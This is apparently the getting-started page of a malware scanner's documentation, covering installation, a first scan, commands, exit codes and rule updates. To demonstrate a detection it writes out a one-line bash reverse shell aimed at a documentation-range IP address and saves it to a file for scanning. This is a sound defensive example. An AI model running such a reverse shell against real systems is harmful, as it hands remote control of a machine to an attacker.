# Getting started

Atomdrift Scan installs with one command and needs no account and no
configuration.

## Install

If you are on a UNIX-flavored host (macOS, Linux, BSD, illumos, Android):

```bash
curl -fsSL https://install.atomdrift.org/scan.sh | sh
```

If you are on Windows:

```powershell
irm https://install.atomdrift.org/scan.ps1 | iex
```

Or, if you have [Rust](https://rust-lang.org/) 1.97 or newer, build it from
source:

```bash
git clone https://github.com/atomdrift-project/scan.git
cd scan && make install
```

### What the installer checks

The installer refuses a release binary whose SHA-256 is not the one in the
release's checksum list. When `cosign` is installed, it also checks the
list's Sigstore signature, and when the GitHub CLI is installed, the binary's
build provenance.

To check a release by hand, set `V` to the version and `T` to your platform,
as named on the [releases page](https://github.com/atomdrift-project/scan/releases):

```bash
V=3.0.0-rc.4 T=x86_64-unknown-linux-gnu
gh release download "v$V" --repo atomdrift-project/scan --pattern "atomscan-$V-$T.tar.gz" --pattern "SHA256SUMS*"
shasum -a 256 --ignore-missing -c SHA256SUMS
cosign verify-blob SHA256SUMS --bundle SHA256SUMS.sigstore.json \
  --certificate-identity "https://github.com/atomdrift-project/scan/.github/workflows/release.yml@refs/tags/v$V" \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
gh attestation verify "atomscan-$V-$T.tar.gz" --repo atomdrift-project/scan
```

### Optional tools

For deeper binary analysis, also install [7-Zip](https://7-zip.org/),
[upx](https://upx.github.io/), and
[innoextract](https://github.com/dscharrer/innoextract).

On Unix-like systems, install upstream 7-Zip rather than `p7zip` — its `7z`
cannot read APFS, so `.dmg` contents go unscanned.

## Your first scan

```bash
atomscan ./project
```

The first scan downloads the rules, models, and known-file filters it needs:
about 700 MB.
atomscan walks directories recursively and unpacks any archive or package it
finds.

You only see suspicious and hostile files; add `--show all` to see every
file. A clean run prints a one-line summary and exits `0`.

## See a detection

To see a detection, write a one-line reverse shell aimed at a documentation
address, and scan it:

```bash
printf 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n' > test.sh
atomscan test.sh
```

atomscan reads the file; it never runs it. You should see something like:

```text
  ●  test.sh
     Hostile 91% · Bash interactive reverse shell with stdin redirection
     c58733f3af55494ea3c4be25510ec303e38e9cae25180ac8252665f9395080f0 · 40 B

        1 │ bash -i >& /dev/tcp/192.0.2.1/4444 0>&1
          ╰ Bash interactive reverse shell with stdin redirection
```

[Understanding results](results.md) walks through each line.

## Common commands

```bash
# Scan a file, directory, or archive recursively:
atomscan ./project

# Fetch a package from its registry and scan it:
atomscan purl npm/left-pad@1.3.0

# Fetch and scan a URL:
atomscan url https://example.com/a.sh

# JSON output for programmatic access:
atomscan -f json ./project

# Scan without making a single network connection:
atomscan --offline ./project

# Show the engine, rules, models, and filters you have installed:
atomscan version

# EXPERIMENTAL: scan running process executables, or triage the wider host:
atomscan ps
atomscan sys
```

## Exit codes

Exit codes make scripting trivial:

- `0`: all samples are benign
- `1`: hostile sample detected
- `2`: suspicious sample detected, or one a review ruled dual-use
- `3`: analysis error
- `4`: the rule set was incomplete, so anything short of hostile proves
  nothing. Re-run it.

[CI and automation](INTEGRATION.md#gate-on-the-exit-code) has the full table
and a policy for gating on it.

## Keeping rules current

atomscan picks up new rules without being asked:

- **automatically**: whenever your rules are more than 24 hours old
- **before a scan**: `-u`
- **without scanning**: `atomscan rules update`, which also installs the NSRL
  allowlist (about 512 MiB the first time)
- **never**: `--no-update`

`atomscan version` shows what you have installed, and how old it is.

## Where to go next

- [Understanding results](results.md) — read a verdict, and act on it
- [Scanning packages and dependencies](packages.md) — vet code before it
  reaches your build
- [Privacy and network behavior](privacy.md) — what leaves your machine

## Installing with a package manager

> **To be written**
>
> - One table: platform, package manager, command (Homebrew tap, winget, and
>   any distribution packages).
> - What the install script does, step by step, and its options
>   (`--method binary`).
> - Supported platforms and architectures, with the support tier of each.
> - A container image, if one is published.

## Upgrading and uninstalling

> **To be written**
>
> - How to upgrade for each install method; what the daily release check
>   prints.
> - How to uninstall completely, including downloaded rules and caches.
> - Version compatibility: which rules work with which engine versions.

## Files and disk use

> **To be written**
>
> - Where rules, models, filters and caches are stored on each platform.
> - Disk and memory needed for a first install and for a typical scan.
> - How to move or clear the cache.
> - Running behind a proxy or a TLS-intercepting gateway.

## A five-minute tour

> **To be written**
>
> - A scripted walk through one real, public, defanged sample of each kind:
>   a package, a binary, an installer script.
> - Expected output for each step, so a reader can confirm the install works.
> - A terminal recording.
